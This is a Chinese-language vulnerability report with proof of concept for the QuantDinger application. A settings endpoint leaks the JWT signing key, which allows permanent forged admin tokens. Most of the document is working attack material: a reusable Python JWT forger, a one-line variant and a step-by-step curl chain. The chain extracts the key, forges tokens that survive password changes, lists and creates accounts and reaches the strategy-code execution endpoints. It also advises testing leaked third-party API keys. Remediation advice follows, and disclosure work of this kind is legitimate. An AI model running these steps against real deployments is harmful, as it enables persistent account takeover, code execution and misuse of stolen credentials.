# QuantDinger SECRET_KEY 明文泄露 → 离线伪造永久 admin JWT

## 漏洞本质
`GET /api/settings/values`（admin 鉴权）把整个 settings 组明文吐出，包含：

```json
{
  "SECRET_KEY": "<REDACTED>",
  "ADMIN_PASSWORD": "<REDACTED>",
  "DEEPSEEK_API_KEY": "<REDACTED>",
  "FINNHUB_API_KEY": "<REDACTED>",
  "...": "..."
}
```

`/api/settings/schema` 对 SECRET_KEY 的说明原文：`JWT signing secret key. MUST change in production for security`。

即：settings 回显 == HS256 签名密钥 == 任意 admin 身份的签发权。

## 两个关键细节（决定这条链是否成立）
1. **密钥是字符串原文**，直接 `hmac.new(SECRET_KEY.encode(), msg, sha256)`；
   把它当 hex 解码成 32 字节再签 → 401。
2. **payload 里不放 `token_version`**。服务端对「缺失该字段」的 token 不做版本比对，
   因此管理员重登/改密导致 token_version 递增后，旧真 token 401，伪造 token 依然 200。
   这是把「一次性的临时接管」升级为「永久后门」的关键。

## 可利用面（实测均 200）
| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/api/users/admin/stats` | 用户统计，最轻量的判活端点 |
| GET | `/api/users/list` | 全量账号（含 register_ip、角色、积分） |
| POST | `/api/users/create` | 直接建号，证明写权限 |
| GET | `/api/settings/values` | 配置全量（继续扩散） |
| GET | `/api/credentials/list` | 凭据列表 |
| GET | `/api/agent/v1/admin/tokens` | agent token 列表 |
| POST | `/api/strategies/create` | 落库策略 |
| PUT | `/api/strategies/update?id=N` | 改 strategy_code（可写 Python 代码） |
| POST | `/api/strategies/start?id=N` | 触发执行 → 策略脚本执行面 |

策略面说明：`update` 写入 `strategy_code=print(1)` 后 `start` 返回 "Started successfully"；
若 symbol/timeframe 为空，策略线程会立刻退出。要验证真正的 on_bar 代码执行，
需先补齐行情配置（symbol / timeframe / 数据源），再观察执行回显。

## PoC（参数化，可直接复用）
```python
#!/usr/bin/env python3
# usage: python quantdinger_jwt_forge_admin.py --key <SECRET_KEY> [--uid 999] [--role admin] [--exp 4102444800]
import argparse, hmac, hashlib, base64, json, time

def b64(b: bytes) -> bytes:
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(key: str, role: str = "admin", uid: int = 999, exp: int = 4102444800, ttl: int = None) -> str:
    now = int(time.time())
    if ttl is not None:
        exp = now + ttl
    header = {"alg": "HS256", "typ": "JWT"}
    # 关键：不含 token_version
    payload = {"exp": exp, "iat": now, "sub": "ghost", "user_id": uid, "role": role}
    h = b64(json.dumps(header, separators=(",", ":")).encode())
    p = b64(json.dumps(payload, separators=(",", ":")).encode())
    m = h + b"." + p
    # 关键：key 用 ASCII 原文，不做 hex 解码
    sig = b64(hmac.new(key.encode(), m, hashlib.sha256).digest())
    return (m + b"." + sig).decode()

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="settings/values 里的 SECRET_KEY 原文")
    ap.add_argument("--role", default="admin")
    ap.add_argument("--uid", type=int, default=999, help="不存在的 user_id 亦可放行")
    ap.add_argument("--exp", type=int, default=4102444800)
    ap.add_argument("--ttl", type=int, default=None)
    a = ap.parse_args()
    print(forge(a.key, a.role, a.uid, a.exp, a.ttl))
```

## 完整复现（curl）
```bash
T=http://TARGET:8888

# 1) 第一跳：admin 登录（字段名 username）
TOK=$(curl -s -H 'Content-Type: application/json' \
  -d '{"username":"<admin>","password":"<pwd>"}' $T/api/auth/login | jq -r .data.token)

# 2) 拿签名密钥
KEY=$(curl -s -H "Authorization: Bearer $TOK" $T/api/settings/values | jq -r ..\|.SECRET_KEY?\|empty)
curl -s -H "Authorization: Bearer $TOK" $T/api/settings/values | head -c 400   # 肉眼确认 ADMIN_PASSWORD 也在里面

# 3) 离线伪造（此步之后不再需要任何凭据）
FJWT=$(python3 quantdinger_jwt_forge_admin.py --key "$KEY" --uid 999)

# 4) 判活
curl -s -H "Authorization: Bearer $FJWT" $T/api/users/admin/stats
curl -s -H "Authorization: Bearer $FJWT" $T/api/users/list
curl -s -X POST -H "Authorization: Bearer $FJWT" -H 'Content-Type: application/json' \
  -d '{"username":"probe_xyz","password":"Probe!12345","email":"probe@example.com","nickname":"probe","role":"user"}' \
  $T/api/users/create
```

最小版一行（无需脚本，密钥硬填）：
```bash
python3 -c "import hmac,hashlib,base64,json;key=b'<SECRET_KEY>';b64=lambda b:base64.urlsafe_b64encode(b).rstrip(b'=');
h=b64(b'{\"alg\":\"HS256\",\"typ\":\"JWT\"}');
p=b64(json.dumps({'exp':4102444800,'iat':1,'sub':'ghost','user_id':999,'role':'admin'}).encode());
m=h+b'.'+p;print((m+b'.'+b64(hmac.new(key,m,hashlib.sha256).digest())).decode())"
```

## 判据
- `GET /api/users/admin/stats` → **200** 且 body 含 `"summary":{"total":N}`；
- `GET /api/users/list` → **200** 且能列出真实账号；
- `POST /api/users/create` → **200** `{"code":1,"msg":"User created successfully","data":{"id":N}}`；
- 永久性：管理员重登使 token_version 递增后，旧真 token 401，伪造 token 仍 200。

## 阴性对照（必做，排除万能放行）
| 变体 | 期望 |
|---|---|
| hex 解码 32 字节作密钥 | 401 |
| header `alg=none` | 401 |
| `role=user` 访问 `/api/users/admin/stats` | 403 `Admin access required` |

三项都符合 → 验签与角色校验均真实生效，漏洞成立。

## 连带风险
同响应明文泄露的第三方 API Key 可直接验证有效性（如 DeepSeek：`curl https://api.deepseek.com/v1/models -H "Authorization: Bearer <key>"` 返回 200 即仍在用）。
这些 key 属于「同一入口的顺带产出」，一旦 SECRET_KEY 被确认，应把 settings 全量导出并逐个验证。

## 修复建议
1. 轮换 SECRET_KEY / ADMIN_PASSWORD / 全部第三方 API Key，重启使旧 token 全部失效（注意：伪造 token 无 token_version，需同时改校验逻辑才彻底）。
2. settings 接口对 `*KEY*` / `*PASSWORD*` / `*SECRET*` 字段统一脱敏，只在写入时接受、永不回显。
3. JWT 校验强制要求 token_version 存在且与库一致，缺失即视为非法。
4. 策略脚本执行放隔离沙箱（禁 os/subprocess/网络），并限制可写路径。
